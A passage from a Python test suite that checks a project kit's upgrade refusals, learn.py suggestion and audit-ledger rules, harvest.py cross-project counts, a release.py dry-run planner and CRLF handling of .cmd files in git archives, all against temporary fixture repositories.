    P_nocommit = make_old("2.8.1", "u_nocommit", commit=False)
    sha_nc = tree_sha(P_nocommit)
    r10, o10 = sh([py, "-I", "-B", UPG, str(P_nocommit), "--apply"])
    check("u10 refuses a target with no git commit (exit 2, REFUSED:, nothing written)",
          r10 == 2 and "REFUSED:" in o10 and tree_sha(P_nocommit) == sha_nc, o10)

    P_unk = make_old("2.8.1", "u_unk")
    (P_unk / ".aw/KIT_VERSION").write_text("2.0.1\n", encoding="utf-8", newline="\n")
    sha_uk = tree_sha(P_unk)
    r11, o11 = sh([py, "-I", "-B", UPG, str(P_unk), "--apply"])
    check("u11 refuses a target whose KIT_VERSION is not in git history (exit 2, REFUSED:, nothing written)",
          r11 == 2 and "REFUSED:" in o11 and "not in the kit's git history" in o11 and tree_sha(P_unk) == sha_uk, o11)

    P_new = make_old("2.8.4", "u_newer")
    (P_new / ".aw/KIT_VERSION").write_text("9.9.9\n", encoding="utf-8", newline="\n")
    sha_nw = tree_sha(P_new)
    r12, o12 = sh([py, "-I", "-B", UPG, str(P_new), "--apply"])
    check("u12 refuses a target newer than the kit (exit 2, REFUSED:, nothing written)",
          r12 == 2 and "REFUSED:" in o12 and "is newer than kit" in o12 and tree_sha(P_new) == sha_nw, o12)

def section_learn(work):
    """M-07 (2.9.0): learn.py kit-behind / stale-proposal (l1-l3) and dev/harvest.py (h1-h4)."""
    import hashlib
    LRN, HRV, py = KIT / "payload/tools/learn.py", str(KIT / "dev/harvest.py"), sys.executable

    def proj(name, ver="2.8.4", kit_home=None, proposals=(), metrics=(), learn=True):
        p = work / f"lrn_{name}"
        (p / ".aw").mkdir(parents=True, exist_ok=True)
        (p / ".hermes/plans").mkdir(parents=True, exist_ok=True)
        (p / "tools").mkdir(parents=True, exist_ok=True)
        (p / ".aw/KIT_VERSION").write_text(ver + "\n", encoding="utf-8", newline="\n")
        (p / "tools/kit.env").write_text("TEST_CMD=x\n" + (f"KIT_HOME={kit_home}\n" if kit_home else ""), encoding="utf-8", newline="\n")
        (p / ".hermes/plans/PROPOSALS.md").write_text("| ID | Date | Proposal | Closes | Owner | Status | Evidence |\n|---|---|---|---|---|---|---|\n"
                                                      + "".join(f"| {i} | {d} | a check | - | Architect | {s} | x |\n" for i, d, s in proposals), encoding="utf-8", newline="\n")
        (p / ".hermes/plans/METRICS.md").write_text("| Date | Type |\n|---|---|\n" + "".join(f"| {d} | queue |\n" for d in metrics), encoding="utf-8", newline="\n")
        if learn:
            shutil.copy(LRN, p / "tools/learn.py")
        return p

    def learn(p):
        r = subprocess.run([py, "-I", "-B", str(LRN), str(p)], capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=120)
        return r.returncode, r.stdout

    kit = work / "lrn_kit"
    (kit / "payload/.aw").mkdir(parents=True, exist_ok=True)
    (kit / "payload/.aw/KIT_VERSION").write_text("2.9.0\n", encoding="utf-8", newline="\n")
    rc_b, o_b = learn(proj("behind", kit_home=kit.as_posix()))
    rc_s, o_s = learn(proj("same", ver="2.9.0", kit_home=kit.as_posix()))
    check("l1 learn.py: kit-behind fires when .aw/KIT_VERSION (2.8.4) < KIT_HOME/payload/.aw/KIT_VERSION (2.9.0) and names UPGRADE_KIT.cmd; an equal version is silent",
          rc_b == 0 and "LEARN SUGGEST kit-behind | .aw/KIT_VERSION 2.8.4 < 2.9.0" in o_b and "UPGRADE_KIT.cmd" in o_b
          and rc_s == 0 and "kit-behind" not in o_s, (o_b, o_s))
    rc_n, o_n = learn(proj("nokey"))
    rc_g, o_g = learn(proj("gone", kit_home=(work / "no_such_kit").as_posix()))
    check("l2 learn.py: no KIT_HOME key, or a KIT_HOME path that does not exist, is silent and does not crash (exit 0, no kit-behind)",
          rc_n == 0 and rc_g == 0 and "kit-behind" not in o_n + o_g and "Traceback" not in o_n + o_g, (o_n, o_g))
    rc_3, o_3 = learn(proj("stale3", proposals=[("P-01", "2026-01-01", "PROPOSED"), ("P-02", "2026-01-01", "VERIFIED")],
                           metrics=["2026-01-01", "2026-01-02", "2026-01-03", "2026-01-04"]))
    rc_2, o_2 = learn(proj("stale2", proposals=[("P-01", "2026-01-01", "PROPOSED")], metrics=["2026-01-01", "2026-01-02", "2026-01-03"]))
    check("l3 learn.py: stale-proposal fires for a PROPOSED row with 3 later METRICS rows (cites PROPOSALS.md:3, a VERIFIED row and a same-day row do not count) and is silent at 2 later rows",
          "LEARN SUGGEST stale-proposal | P-01 PROPOSED since 2026-01-01, 3 later METRICS rows, PROPOSALS.md:3" in o_3 and "P-02" not in o_3
          and "stale-proposal" not in o_2, (o_3, o_2))
    led = ("AUD-01 | HIGH | a | OPEN\nAUD-02 | HIGH | b | OPEN\nAUD-03 | MED | c | OPEN\nAUD-03 | MED | c | OPEN\nAUD-04 | LOW | d | FIXED\n"
           "### 2026-01-02 STATUS AUD-01 FIXED | g\n- 2026-01-02 AUD-02 FIXED. prose, not a status row\n### 2026-01-03 STATUS AUD-04 OPEN | reopened\n")
    p4a, p4b = proj("status4a"), proj("status4b")
    (p4a / ".hermes/plans/AUDIT_LEDGER.md").write_text(led, encoding="utf-8", newline="\n")
    (p4b / ".hermes/plans/AUDIT_LEDGER.md").write_text(led + "".join(f"AUD-{n:02d} | LOW | e | OPEN\n" for n in range(5, 10)), encoding="utf-8", newline="\n")
    (_r4a, o_4a), (_r4b, o_4b) = learn(p4a), learn(p4b)
    check("l4 learn.py (S-07): a later `STATUS AUD-NN FIXED|OPEN` row wins over the finding row, prose `AUD-02 FIXED.` does not, a repeated id counts once: `1 CRIT/HIGH OPEN: AUD-02, AUDIT_LEDGER.md:2`, no backlog at 3 open, `8 OPEN findings` with 5 more",
          "LEARN SUGGEST open-severe | 1 CRIT/HIGH OPEN: AUD-02, AUDIT_LEDGER.md:2 |" in o_4a and "ledger-backlog" not in o_4a
          and "LEARN SUGGEST ledger-backlog | 8 OPEN findings |" in o_4b, (o_4a, o_4b))

    FAILRX = next(x for x in (KIT / "payload/tools/kit.env").read_text(encoding="utf-8").splitlines() if x.startswith("FAIL_REGEX="))

    def lp(name, runs=(), ledger=None, regex=True):
        # S-91 fixture: a proj() whose kit.env carries the kit's own FAIL_REGEX line; runs = (file name, text) pairs
        p = proj(name)
        if regex:
            with open(p / "tools/kit.env", "a", encoding="utf-8", newline="\n") as f:
                f.write(FAILRX + "\n")
        (p / ".hermes/plans/gate_output").mkdir(parents=True, exist_ok=True)
        for fn, tx in runs:
            (p / ".hermes/plans/gate_output" / fn).write_text(tx, encoding="utf-8", newline="\n")
        if ledger is not None:
            (p / ".hermes/plans/AUDIT_LEDGER.md").write_text(ledger, encoding="utf-8", newline="\n")
        return p
    RED, GREEN = "$ x\nFAILED (failures=1)\n", "$ x\nOK\n"
    o5a = learn(lp("pfx", [("a.txt", RED + 3 * "timeout --signal=KILL 60 python3 t.py\n")]))[1]
    o5b = learn(lp("tmo", [("a.txt", RED + 3 * "timed out after 60 s\n")]))[1]
    check("l5 learn.py (S-91): in a red run file 3 lines `timeout --signal=KILL 60 python3 t.py` (the LAW-3 prefix) give no recurring-timeout, 3 lines `timed out after 60 s` give `recurring-timeout | 3 hits`",
          "recurring-timeout" not in o5a and "LEARN SUGGEST recurring-timeout | 3 hits," in o5b, (o5a, o5b))
    o6a = learn(lp("nohdr", [("a.txt", "FAILED (failures=1)\n" + 3 * "x outside OWNS\n")]))[1]
    o6b = learn(lp("green", [("a.txt", GREEN + 3 * "x outside OWNS\n")]))[1]
    o6c = learn(lp("red", [("a.txt", RED + 3 * "x outside OWNS\n")]))[1]
    check("l6 learn.py (S-91): 3 `x outside OWNS` lines are silent in a gate_output .txt without a `$ ` header and in a green run file, and give `recurring-out-of-OWNS | 3 hits` in a red run file",
          "out-of-OWNS" not in o6a + o6b and "LEARN SUGGEST recurring-out-of-OWNS | 3 hits," in o6c, (o6a, o6b, o6c))
    L = "- x outside OWNS\n"
    o7a = learn(lp("blk", ledger="### 2026-01-01 RE-AUDIT after T-1\n" + 3 * L))[1]
    o7b = learn(lp("blk2", ledger="### 2026-01-01 RE-AUDIT after T-1\n" + 2 * L + "### 2026-01-02 notes\n" + 3 * L))[1]
    o7c = learn(lp("sug", ledger="### 2026-01-02 notes\n" + 3 * "- LEARN SUGGEST recurring-x | 3 hits, e.g. x outside OWNS\n"))[1]
    o7d = learn(lp("pass", [("a.txt", RED + 3 * "PASS outside OWNS\n")]))[1]
    check("l7 learn.py (S-91): ledger lines under a `### ... RE-AUDIT` heading, lines holding `LEARN SUGGEST`, and `PASS` lines of a red run file are not mined; the block ends at the next `### ` heading (3 lines under `### notes` fire with 3 hits, the 2 inside the block are not counted)",
          "out-of-OWNS" not in o7a + o7c + o7d and "LEARN SUGGEST recurring-out-of-OWNS | 3 hits," in o7b, (o7a, o7b, o7c, o7d))
    blind = work / "lrn_blind"
    blind.mkdir(parents=True, exist_ok=True)
    rc8, o8 = learn(blind)
    check("l8 learn.py (S-91): a root without .hermes/plans prints `LEARN BLIND` as the last line and exits 3, never `LEARN OK`",
          rc8 == 3 and o8.strip().splitlines()[-1].startswith("LEARN BLIND ") and "LEARN OK" not in o8, (rc8, o8))

    o5c = learn(lp("pfxtmo", [("a.txt", RED + 3 * "timeout --signal=KILL 60 python3 t.py: timed out after 60 s\n")]))[1]
    check("l5c learn.py (S-92): 3 red-run lines `timeout --signal=KILL 60 python3 t.py: timed out after 60 s` still give `recurring-timeout | 3 hits` (the LAW-3 prefix is stripped, the words stay)",
          "LEARN SUGGEST recurring-timeout | 3 hits," in o5c, o5c)
    o9 = learn(lp("st9", ledger="AUD-01 | HIGH | a | OPEN\n- STATUS AUD-01 2026-01-02: FIXED (x)\n"))[1]
    check("l9 learn.py (S-92): the dated shape `STATUS AUD-01 2026-01-02: FIXED` closes the finding -> no open-severe",
          "open-severe" not in o9, o9)
    o10 = learn(lp("st10", ledger="AUD-02 | HIGH | b | OPEN\n| AUD-02 | HIGH | b | see above |\n"))[1]
    check("l10 learn.py (S-92): a later table-shaped line does not overwrite the first row's status -> open-severe names AUD-02",
          "LEARN SUGGEST open-severe | 1 CRIT/HIGH OPEN: AUD-02, AUDIT_LEDGER.md:1 |" in o10, o10)
    o11 = learn(lp("st11", ledger="AUD-03 | HIGH | c\n- STATUS AUD-04 / AUD-05 2026-01-02: FIXED\n"))[1]
    u11 = next((x for x in o11.splitlines() if x.startswith("LEARN SUGGEST status-unreadable |")), "")
    check("l11 learn.py (S-92): a finding without a status and a combined `STATUS AUD-04 / AUD-05` line give ONE status-unreadable naming AUD-03 and citing AUDIT_LEDGER.md:2; AUD-03 is not open-severe",
          "AUD-03" in u11 and "AUDIT_LEDGER.md:2" in u11 and "open-severe" not in o11, o11)
    check("l9b learn.py (S-93): the l9 ledger (a row, then `STATUS AUD-01 2026-01-02: FIXED`) gives no status-unreadable",
          "status-unreadable" not in o9, o9)
    o11b = learn(lp("st11b", ledger="- STATUS AUD-09 2026-01-02: OPEN\n"))[1]
    check("l11b learn.py (S-93): a well-shaped STATUS line for an id with no finding row creates no finding: no open-severe, no status-unreadable, last line `LEARN OK`",
          "open-severe" not in o11b and "status-unreadable" not in o11b and o11b.strip().splitlines()[-1] == "LEARN OK", o11b)

    def ak(p, rows=(), wl=""):
        # S-93 fixture: LEARN_ACK.md with the given table rows and an optional WORKLOG.md
        (p / ".hermes/plans/LEARN_ACK.md").write_text("| Key | Hits | Date | Reason |\n|---|---|---|---|\n" + "".join(r + "\n" for r in rows), encoding="utf-8", newline="\n")
        if wl:
            (p / ".hermes/plans/WORKLOG.md").write_text(wl, encoding="utf-8", newline="\n")
        return p
    OW = "| recurring-out-of-OWNS | 3 | 2026-01-01 | x |"
    l12a = learn(ak(lp("ak12a", [("a.txt", RED + 5 * "x outside OWNS\n")]), [OW]))[1]
    l12c = learn(ak(lp("ak12c", [("a.txt", RED + 6 * "x outside OWNS\n")]), [OW]))[1]
    check("l12 learn.py (S-93): a row `| recurring-out-of-OWNS | 3 |` hides the family at 5 hits (5 < 3 + 3): a line starting `LEARN ACKED 1 unreadable=0 (LEARN_ACK.md)`, no suggestion, last line `LEARN OK`; at 6 hits it returns, last line `LEARN SUGGEST 1`, no ACKED line",
          "recurring-out-of-OWNS" not in l12a and any(x.startswith("LEARN ACKED 1 unreadable=0 (LEARN_ACK.md)") for x in l12a.splitlines())
          and l12a.strip().splitlines()[-1] == "LEARN OK"
          and "LEARN SUGGEST recurring-out-of-OWNS | 6 hits," in l12c and "LEARN ACKED" not in l12c and l12c.strip().splitlines()[-1] == "LEARN SUGGEST 1", (l12a, l12c))
    l12d = learn(ak(lp("ak12d", [("a.txt", RED + 3 * "x outside OWNS\n")]), ["| recurring-out | 3 | 2026-01-01 | x |"]))[1]
    check("l12b learn.py (S-93): a row keyed `recurring-out` (a prefix of the kind) hides nothing: `recurring-out-of-OWNS | 3 hits` stays, no LEARN ACKED line",
          "LEARN SUGGEST recurring-out-of-OWNS | 3 hits," in l12d and "LEARN ACKED" not in l12d, l12d)
    W9 = "".join(f"## {c} | 2026-01-01 | FAIL | x\n" for c in ("CHK-9", "CHK-9", "CHK-2", "CHK-2"))
    l13a = learn(ak(lp("ak13", []), ["| unstable-card CHK-9 | 2 | 2026-01-01 | x |"], W9))[1]
    check("l13 learn.py (S-93): a row `| unstable-card CHK-9 | 2 |` hides CHK-9 (count 2 from the evidence, not 9 from the id) and leaves CHK-2 shown; one hidden, last line `LEARN SUGGEST 1`",
          "unstable-card | CHK-9:" not in l13a and "LEARN SUGGEST unstable-card | CHK-2: 2 FAIL/STOP" in l13a
          and "LEARN ACKED 1 unreadable=0 (LEARN_ACK.md)" in l13a and l13a.strip().splitlines()[-1] == "LEARN SUGGEST 1", l13a)
    W7 = "".join(f"## CHK-7 | 2026-01-01 | FAIL | x\n" for _ in range(2))
    l13b = learn(ak(lp("ak13b", []), ["| unstable-card CHK-7 | 2 | 2026-01-01 | x |", "| unstable-card CHK-7 | two | 2026-01-01 | x |"], W7))[1]
    check("l13b learn.py (S-93): the LAST row of a key decides: a valid row then a row with Hits `two` shows CHK-7 and prints `LEARN ACKED 0 unreadable=1 (LEARN_ACK.md)`",
          "LEARN SUGGEST unstable-card | CHK-7: 2 FAIL/STOP" in l13b and "LEARN ACKED 0 unreadable=1 (LEARN_ACK.md)" in l13b, l13b)
    W1 = "".join("## CHK-1 | 2026-01-01 | FAIL | x\n" for _ in range(2))
    l14 = learn(ak(lp("ak14", [("a.txt", RED + 3 * "x outside OWNS\n")]), ["| recurring-out-of-OWNS | two | 2026-01-01 | x |", "| unstable-card CHK-1 | 2 | 2026-01-01 |  |"], W1))[1]
    check("l14 learn.py (S-93): a row with Hits `two` and a row with an empty Reason hide nothing and count 2 unreadable: `recurring-out-of-OWNS | 3 hits` and `unstable-card | CHK-1` stay, `LEARN ACKED 0 unreadable=2 (LEARN_ACK.md)`, last line `LEARN SUGGEST 2` (the ACKED line does not start with `LEARN SUGGEST`)",
          "LEARN SUGGEST recurring-out-of-OWNS | 3 hits," in l14 and "LEARN ACKED 0 unreadable=2 (LEARN_ACK.md)" in l14.splitlines()
          and "LEARN SUGGEST unstable-card | CHK-1: 2 FAIL/STOP" in l14
          and l14.strip().splitlines()[-1] == "LEARN SUGGEST 2" and sum(x.startswith("LEARN SUGGEST ") for x in l14.splitlines()) == 3, l14)
    MET = ["2026-01-01", "2026-01-02", "2026-01-03", "2026-01-04"]
    l15 = learn(ak(proj("ak15", proposals=[("P-01", "2026-01-01", "PROPOSED")], metrics=MET), ["| stale-proposal P-01 | 1 | 2026-01-01 | x |"]))[1]
    check("l15 learn.py (S-103): a row `| stale-proposal P-01 | 1 |` hides the proposal (count 1 + 3 > 3 from the evidence, not 2026 from the date): no line starts `LEARN SUGGEST stale-proposal`, a line starts `LEARN ACKED 1 unreadable=0 (LEARN_ACK.md)`",
          not any(x.startswith("LEARN SUGGEST stale-proposal") for x in l15.splitlines()) and any(x.startswith("LEARN ACKED 1 unreadable=0 (LEARN_ACK.md)") for x in l15.splitlines()), l15)
    l15b = learn(ak(proj("ak15b", proposals=[("P-01", "2026-01-01", "PROPOSED")], metrics=MET), ["| stale-proposal P-01 | 0 | 2026-01-01 | x |"]))[1]
    check("l15b learn.py (S-103): the same project with Hits `0` shows `LEARN SUGGEST stale-proposal | P-01` and no LEARN ACKED line (3 < 0 + 3 is false)",
          any(x.startswith("LEARN SUGGEST stale-proposal | P-01") for x in l15b.splitlines()) and "LEARN ACKED" not in l15b, l15b)
    l15c = learn(ak(proj("ak15c", kit_home=kit.as_posix()), ["| kit-behind | 0 | 2026-01-01 | x |"]))[1]
    check("l15c learn.py (S-103): a `kit-behind` row hides nothing (its evidence `2.8.4 < 2.9.0` holds no standalone count): `LEARN SUGGEST kit-behind | .aw/KIT_VERSION 2.8.4 < 2.9.0` stays, no LEARN ACKED line",
          "LEARN SUGGEST kit-behind | .aw/KIT_VERSION 2.8.4 < 2.9.0" in l15c and "LEARN ACKED" not in l15c, l15c)

    def tree_sha(p):
        h = hashlib.sha256()
        for f in sorted(x for x in p.rglob("*") if x.is_file()):
            h.update(f.relative_to(p).as_posix().encode() + b"\0" + f.read_bytes())
        return h.hexdigest()
    a = proj("ha", kit_home=kit.as_posix(), proposals=[("P-01", "2026-01-01", "PROPOSED")])
    b = proj("hb", kit_home=kit.as_posix())
    c = proj("hc", learn=False)
    before = [tree_sha(x) for x in (a, b, c)]
    r = subprocess.run([py, "-I", "-B", HRV, str(a), str(b), str(c)], capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=300)
    out = r.stdout.splitlines()
    check("h1 harvest.py writes nothing in the projects it reads (tree sha before == after for all three)",
          r.returncode == 0 and [tree_sha(x) for x in (a, b, c)] == before, r.stdout + r.stderr)
    check("h2 harvest.py: a family met in 2 projects is cross_project (kit-behind in lrn_ha and lrn_hb), one met once is not (proposed)",
          "CROSS kit-behind projects=2" in out and not any(x.startswith("CROSS proposed") for x in out)
          and "CANDIDATE lrn_ha:PROPOSALS.md:3 proposed | P-01 a check" in out, out)
    check("h3 harvest.py: a project without tools/learn.py is `SKIP <name> no tools/learn.py`, not a crash",
          "SKIP lrn_hc no tools/learn.py" in out and "Traceback" not in r.stderr, (out, r.stderr))
    check("h4 harvest.py: the last line is `HARVEST projects=2 suggestions=3 families=2 cross_project=1`",
          bool(out) and out[-1] == "HARVEST projects=2 suggestions=3 families=2 cross_project=1", out[-3:])


def section_release(work):
    """M-17 (2.9.18, S-249): dev/release.py --dry-run prints the preconditions and the commands of a release (rl1-rl14); *.cmd are CRLF in an archive (AUD-201)."""
    REL = str(KIT / "dev/release.py")
    base = work / "rel ease"
    base.mkdir()
    cfg = base / "gitconfig"
    cfg.write_text("[user]\n\tname = T\n\temail = t@e\n[core]\n\tautocrlf = false\n", encoding="utf-8", newline="\n")
    env = dict(os.environ, GIT_CONFIG_GLOBAL=str(cfg), GIT_CONFIG_NOSYSTEM="1")

    def g(d, *a):
        r = subprocess.run(["git", "-C", str(d), *a], capture_output=True, env=env, timeout=120)
        assert r.returncode == 0, (a, r.stderr)
        return r.stdout

    def put(d, rel, data):
        (d / rel).parent.mkdir(parents=True, exist_ok=True)
        (d / rel).write_bytes(data)

    def commit(d, msg="c"):
        g(d, "add", "-A")
        g(d, "commit", "-q", "-m", msg)

    def init(d):
        d.mkdir(parents=True)
        g(d, "init", "-q")
        g(d, "symbolic-ref", "HEAD", "refs/heads/main")

    R, S = base / "green/the release", base / "green/the staging"
    init(R)
    for rel, data in ((".gitattributes", (KIT / ".gitattributes").read_bytes()), ("CHANGELOG.md", b"# C\n\n## 2.0.0 - d\n"),
                      ("payload/.aw/KIT_VERSION", b"2.0.0\n"), ("payload/tools/kit.env", b"A=\n"), ("run.cmd", b"@echo off\r\n"),
                      ("upgrade_kit.cmd", b"@echo off\r\n"), ("a.txt", b"one\n"), ("gone.txt", b"g\n")):
        put(R, rel, data)
    commit(R)
    subprocess.run(["git", "clone", "-q", str(R), str(S)], check=True, capture_output=True, env=env, timeout=120)
    for rel, data in (("CHANGELOG.md", b"# C\n\n## 2.0.1 - d\n\n## 2.0.0 - d\n"), ("payload/.aw/KIT_VERSION", b"2.0.1\n"),
                      ("payload/tools/kit.env", b"A=\nB=\n"), ("a.txt", b"two\n"), ("new dir/new file.txt", b"n\n")):
        put(S, rel, data)
    (S / "gone.txt").unlink()
    commit(S)

    def pair(name):
        shutil.copytree(base / "green", base / name)
        g(base / name / "the staging", "remote", "set-url", "origin", str(base / name / "the release"))
        return base / name / "the release", base / name / "the staging"

    def run(r_, s_, *extra):
        p = subprocess.run([sys.executable, "-I", "-B", REL, "--staging", str(s_), "--release", str(r_), "--dry-run", *extra],
                           capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=300)
        out = p.stdout.splitlines()
        return p.returncode, out, sorted(ln.split()[2].rstrip(":") for ln in out if ln.startswith("PRE FAIL "))

    def snap(d):
        return {f.relative_to(d).as_posix(): f.read_bytes() for f in sorted(d.rglob("*")) if f.is_file()}

    def status(d):
        return g(d, "--no-optional-locks", "status", "--porcelain", "--untracked-files=all")

    os.utime(S / "run.cmd", (1, 1))
    os.utime(R / "run.cmd", (1, 1))   # a plain `git status` would now rewrite the index
    before = snap(R), snap(S), status(R), status(S)
    rc, out, bad = run(R, S)
    text = "\n".join(out)
    after = snap(R), snap(S), status(R), status(S)
    check("rl1 release.py --dry-run on a green pair: exit 0, seven PRE OK, STEP 1..6, last line `RELEASE PLAN steps=6 pre_failed=0`",
          rc == 0 and not bad and sum(x.startswith("PRE OK ") for x in out) == 7 and [x.split()[1] for x in out if x.startswith("STEP ")] == list("123456")
          and out[-1:] == ["RELEASE PLAN steps=6 pre_failed=0"], (rc, bad, out[-40:]))
    check("rl2 release.py --dry-run leaves both folders byte-identical (.git too) and `git status` unchanged", rc == 0 and before == after,
          [k for i in (0, 1) for k in set(before[i]) | set(after[i]) if before[i].get(k) != after[i].get(k)])
    check("rl3 release.py prints the file list with its A/M/D letters and the kit.env baseline reminder; without --project the words PROJECT LIST NEEDED",
          {"FILE A new dir/new file.txt", "FILE M a.txt", "FILE D gone.txt"} <= set(out) and "--allow tools/kit.env" in text and "PROJECT LIST NEEDED" in text, out[:40])
    cmds = [x.strip() for x in out if x.startswith("  ") and not x.strip().startswith("#")]
    check("rl4 a path with a space stays quoted in every printed command, and no command adds with -A",
          bool(cmds) and any("rel ease" in c for c in cmds) and not any("rel ease" in re.sub(r'"[^"]*"', "", c) for c in cmds)
          and not any(" add -A" in c for c in cmds), cmds)
    r2, s2 = pair("projects")
    rc, out, bad = run(r2, s2, "--project", str(base / "my proj"))
    hit = [x for x in out if "upgrade_project.py" in x and "my proj" in x]
    check("rl5 release.py --project prints one upgrade_project.py dry run and one --apply per project",
          rc == 0 and len(hit) == 2 and not hit[0].endswith("--apply") and hit[1].endswith("--apply") and "PROJECT LIST NEEDED" not in "\n".join(out), hit)
    p = subprocess.run([sys.executable, "-I", "-B", REL, "--staging", str(S), "--release", str(R)], capture_output=True, text=True, env=env, timeout=120)
    check("rl6 release.py without --dry-run exits 2, says execution is not built and writes nothing",
          p.returncode == 2 and "execution is not built" in p.stdout and (snap(R), snap(S)) == before[:2], (p.returncode, p.stdout, p.stderr))

    def red(label, name, want, breaker):
        r_, s_ = pair(name)
        breaker(r_, s_)
        rc, out, bad = run(r_, s_)
        check(label, rc == 1 and bad == sorted(want) and out[-1:] == [f"RELEASE PLAN steps=6 pre_failed={len(want)}"], (rc, bad, out[:30]))

    def edit(changes):
        def f(r_, s_):
            for rel, data in changes:
                put(s_, rel, data)
            commit(s_)
        return f

    def release_only(r_, s_):
        put(r_, "only.txt", b"o\n")
        commit(r_)
        g(s_, "fetch", "-q", "origin")

    def lf_cmd(r_, s_):
        put(s_, "run.cmd", b"@echo off\r\n")   # CRLF in the working tree, LF in an archive: the working tree must not be asked
        put(s_, ".gitattributes", b"* text=auto eol=lf\nupgrade_kit.cmd -text\n")
        commit(s_)

    red("rl7 RED: an untracked file in the staging tree -> PRE FAIL clean only", "dirty_s", ["clean"], lambda r_, s_: put(s_, "x.txt", b"x\n"))
    red("rl7b RED: an untracked file in the release folder -> PRE FAIL clean only", "dirty_r", ["clean"], lambda r_, s_: put(r_, "x.txt", b"x\n"))
    red("rl8 RED: a release commit that staging has not fetched -> PRE FAIL origin-head only", "behind", ["origin-head"],
        lambda r_, s_: g(r_, "commit", "-q", "--allow-empty", "-m", "e"))
    red("rl9 RED: a change made only in the release folder -> PRE FAIL release-history only", "undo", ["release-history"], release_only)
    red("rl10 RED: KIT_VERSION of staging not higher than the release's -> PRE FAIL version only", "samever", ["version"],
        edit((("CHANGELOG.md", b"# C\n\n## 2.0.0 - d\nx\n"), ("payload/.aw/KIT_VERSION", b"2.0.0\n"))))
    red("rl11 RED: the top CHANGELOG heading names another version -> PRE FAIL changelog only", "log", ["changelog"],
        edit((("CHANGELOG.md", b"# C\n\n## 2.0.0 - d\n"),)))
    red("rl12 RED: staging equal to the release -> PRE FAIL file-list (and version: an equal tree has an equal version)", "empty", ["file-list", "version"],
        lambda r_, s_: g(s_, "reset", "-q", "--hard", "origin/main"))
    red("rl13 RED: an archive would hold an LF .cmd (working tree CRLF) -> PRE FAIL cmd-crlf only", "lfcmd", ["cmd-crlf"], lf_cmd)

    if BASH:   # step 3 is run as printed, on its own pair
        r_, s_ = pair("run3")
        rc, out, bad = run(r_, s_)
        a = next((i for i, x in enumerate(out) if x.startswith("STEP 3")), 0)
        b = next((i for i, x in enumerate(out) if x.startswith("STEP 4")), 0)
        script = "set -e\n" + "\n".join(x.strip() for x in out[a + 1:b]) + "\n"
        p = subprocess.run([BASH, "-c", script], capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=300)
        check("rl14 the printed commit commands, run as they stand in bash, give the release folder a HEAD with the tree of staging HEAD and a clean status",
              p.returncode == 0 and b > a > 0 and g(r_, "rev-parse", "HEAD^{tree}") == g(s_, "rev-parse", "HEAD^{tree}") and not status(r_),
              (p.returncode, p.stdout, p.stderr, script))
        O, T = base / "old/the release", base / "old/the staging"   # a release folder whose launcher was checked out LF
        init(O)
        for rel, data in ((".gitattributes", b"* text=auto eol=lf\n"), ("CHANGELOG.md", b"# C\n\n## 2.0.0 - d\n"),
                          ("payload/.aw/KIT_VERSION", b"2.0.0\n"), ("run.cmd", b"@echo off\n")):
            put(O, rel, data)
        commit(O)
        subprocess.run(["git", "clone", "-q", str(O), str(T)], check=True, capture_output=True, env=env, timeout=120)
        for rel, data in ((".gitattributes", (KIT / ".gitattributes").read_bytes()), ("CHANGELOG.md", b"# C\n\n## 2.0.1 - d\n"),
                          ("payload/.aw/KIT_VERSION", b"2.0.1\n")):
            put(T, rel, data)
        commit(T)
        rc, out, bad = run(O, T)
        a = next((i for i, x in enumerate(out) if x.startswith("STEP 3")), 0)
        b = next((i for i, x in enumerate(out) if x.startswith("STEP 4")), 0)
        p = subprocess.run([BASH, "-c", "set -e\n" + "\n".join(x.strip() for x in out[a + 1:b]) + "\n"], capture_output=True, env=env, timeout=300)
        check("rl15 after the printed commit commands a .cmd the release folder had checked out LF is CRLF on disk, status clean (a new project copies the folder's bytes)",
              p.returncode == 0 and (O / "run.cmd").read_bytes() == b"@echo off\r\n" and not status(O), (rc, bad, (O / "run.cmd").read_bytes(), p.stderr))
    else:
        skip("rl14 the printed commit commands run in bash", "no bash")
        skip("rl15 the printed commit commands leave CRLF launchers in the release folder", "no bash")

    Z = base / "zip"
    init(Z)
    put(Z, ".gitattributes", (KIT / ".gitattributes").read_bytes())
    names = sorted(f.name for f in KIT.glob("*.cmd"))
    for n in names:
        put(Z, n, (KIT / n).read_bytes())
    commit(Z)
    bare = {}
    for auto in ("false", "true"):
        with zipfile.ZipFile(io.BytesIO(g(Z, "-c", f"core.autocrlf={auto}", "archive", "--format=zip", "HEAD"))) as z:
            bare.update({f"{n}[autocrlf={auto}]": len(re.findall(rb"(?<!\r)\n", z.read(n))) for n in names})
    check("crlf1 `git archive` of a repository with the kit's .gitattributes holds every kit .cmd with CRLF only, core.autocrlf false or true (AUD-201)",
          len(names) >= 5 and not any(bare.values()), bare)


def section_flow(work):
    """M-23 (2.9.7): tools/flow.py stats prints measured flow numbers from the registers, MISSING when a source is absent (f1-f5)."""
    FLW, py = KIT / "payload/tools/flow.py", sys.executable

    def mk(name, files):
        p = work / f"flow_{name}"
        for rel, txt in files.items():
            (p / ".hermes/plans" / rel).parent.mkdir(parents=True, exist_ok=True)
            (p / ".hermes/plans" / rel).write_text(txt, encoding="utf-8", newline="\n")
        (p / ".hermes/plans").mkdir(parents=True, exist_ok=True)
        return p

    def flow(p, *extra, first="stats"):
        r = subprocess.run([py, "-I", "-B", str(FLW), *([first] if first else []), str(p), *extra], capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=120)
        return r.returncode, r.stdout

    row = lambda s, d, e: f"| {s} | {d} | {e} | M-01 | x |\n"
    full = mk("full", {
        "STEPS.md": "".join([row("S-01", "2026-01-01", "PLANNED"), row("S-02", "2026-01-01", "PLANNED"), row("S-03", "2026-01-02", "PLANNED"), row("S-01", "2026-01-03", "ACCEPTED"),
                             row("S-03", "2026-01-04", "OBSOLETE"), row("S-04", "2026-01-04", "PLANNED"), row("S-04", "2026-01-05", "BLOCKED")]),
        "MODULES.md": "| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |\n|---|---|---|---|---|---|---|---|---|\n"
                      + "".join(f"| {m} | a | p | f | - | W-1 | g | architect | {s} |\n" for m, s in (("M-01", "ACTIVE"), ("M-02", "PLANNED"), ("M-03", "DONE"))),
